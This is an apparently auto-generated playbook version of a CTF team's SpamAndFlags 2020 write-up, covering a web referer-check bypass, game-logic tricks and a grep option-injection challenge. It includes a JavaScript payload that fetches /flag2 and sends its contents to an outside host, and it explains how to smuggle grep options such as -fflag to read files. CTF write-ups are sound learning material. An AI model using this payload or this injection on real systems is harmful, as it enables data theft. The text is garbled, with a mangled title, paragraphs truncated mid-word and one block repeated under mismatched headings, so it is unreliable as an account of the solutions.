# S㎩mAndFlags Uけimate w呎は屸de C㏊mᒆonship Teaser ꕫꕫ - ㎩㏚i㎄ Edition

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1E7E52A3427C18F7`
> Repository: balsn/ctf_writeup
> Original path: 20200509-spamandflags/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200509-spamandflags/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 20200509 Spamandflags
**Difficulty:** 

## Description

Various ways to bypass referer check in the same origin: Use history.pushState to bypass referer check. It seems that specifiying referer in fetch() can also works. The flag <REDACTED_FLAG> indicates that the intended solution is about service worker, but I didn't use that.

## Concept

Various ways to bypass referer check in the same origin: Use history.pushState to bypass referer check. It seems that specifiying referer in fetch() can also works. The flag <REDACTED_FLAG> indicates that the intended solution is about service worker, but I didn't use that.

## Objective

Reproduce the documented solution for S㎩mAndFlags Uけimate w呎は屸de C㏊mᒆonship Teaser ꕫꕫ - ㎩㏚i㎄ Edition and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Pwnzi 2 & 3
- 2. Crouch can reset attack timer
- 2. Crouch can reset attack timer (command 2)
- 2. Crouch can reset attack timer (command 3)

## Tools

python, file

## Phases

### analysis: Pwnzi 2 & 3

Various ways to bypass referer check in the same origin: Use history.pushState to bypass referer check. It seems that specifiying referer in fetch() can also works. The flag <REDACTED_FLAG> indicates that the intended solution is about service worker, but I didn't use that.

Documented artifact:

history.pushState({}, "", "/profile.html");
setInterval(_ => {
  fetch('//example.com/?ping');
}, 1000);
fetch('/flag2').then(r=>r.text()).then(t=>fetch('//example.com/?'+encodeURI(t)));

### exploitation: 2. Crouch can reset attack timer

According to Player.py. you can crouch immediately after you punch to reset the attack timer. By repeating punch and crouch, you can deal one damage per two frames. This trick helps you quickly kill TRex ... def startCrouching(self): if not self.crouching and self.onGround: self.crouching = True self.attackTimer = 0 self.collRect = Rect(20, 32, 26, 18) ... def placeOrbOnStand(self): if self.isImmobile(): return if self.isAttacking() or not self.onGround: return False if not self.holdingOrb: retu

Documented artifact:
By using these two tricks, I got the first two flags

#### 3. Write a script to produce moveset

Human makes mistakes, so I wrote a script to produce the moveset. A mistake-free moveset saves lots of frame.

Then I got the third flag.

#### 4. Place one orb on two orb holders

I found that there are two orb holders which are very close to each other. I thought maybe we can place one orb on two orb holders. By analyzing the code below at `Player.py`, I found we can trigger two orb holders when standing between them.

**Expected:** After the fix

### exploitation: 2. Crouch can reset attack timer (command 2)

According to Player.py. you can crouch immediately after you punch to reset the attack timer. By repeating punch and crouch, you can deal one damage per two frames. This trick helps you quickly kill TRex ... def startCrouching(self): if not self.crouching and self.onGround: self.crouching = True self.attackTimer = 0 self.collRect = Rect(20, 32, 26, 18) ... def placeOrbOnStand(self): if self.isImmobile(): return if self.isAttacking() or not self.onGround: return False if not self.holdingOrb: retu

Documented artifact:
This trick helps me get the fourth flag and the fifth flag.

#### 5. Skip the second orbspike

This is the last trick I found: When you are damaged, you'll be invulnerable in a short period. But only the second orbspike can be skipped by this trick.

That's all. Now we can get all the flags.

https://pastebin.com/1XTVWxFG

## Pwn

### Environmental Issues

This write-up is for the unpatched version. For the patched version, we didn't find the `BASH_FUNC_[function name]%%` trick and got no flag in that challenge.

After you saw the releasing of the patched version, check what's the patch:

Original

**Expected:** After the fix

### exploitation: 2. Crouch can reset attack timer (command 3)

According to Player.py. you can crouch immediately after you punch to reset the attack timer. By repeating punch and crouch, you can deal one damage per two frames. This trick helps you quickly kill TRex ... def startCrouching(self): if not self.crouching and self.onGround: self.crouching = True self.attackTimer = 0 self.collRect = Rect(20, 32, 26, 18) ... def placeOrbOnStand(self): if self.isImmobile(): return if self.isAttacking() or not self.onGround: return False if not self.holdingOrb: retu

Documented artifact:
This is the only line being modified in the shell code (there are some unimportant changes in other files though). Clearly, the vulnerability is to put option(s) to grep.

Check the manual for any option that could read a file, we found `-f [FILE]` would read the patterns from the FILE. After testing, we confirmed that it could be put as `-fflag` (without whitespace), and we could also use `-eFlagFragment`. They provide almost same effects and, the most important, we still got room for more short options.

We could put `-r` since grep searches the working directory if no file operand is given (note that `issues.txt` is fed by redirection). Now with `-reFlagFragment`, it works locally without sandbox. But this would timeout in the sandbox and abort the connection immediately for remote (couldn't even get the output from `challenge.py`).

There are many options to optimize the search. The only useful one I found is `-I` to ignore all binary files. Now put `-rIeFlag

**Expected:** After the fix

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20200509-spamandflags/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200509-spamandflags/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
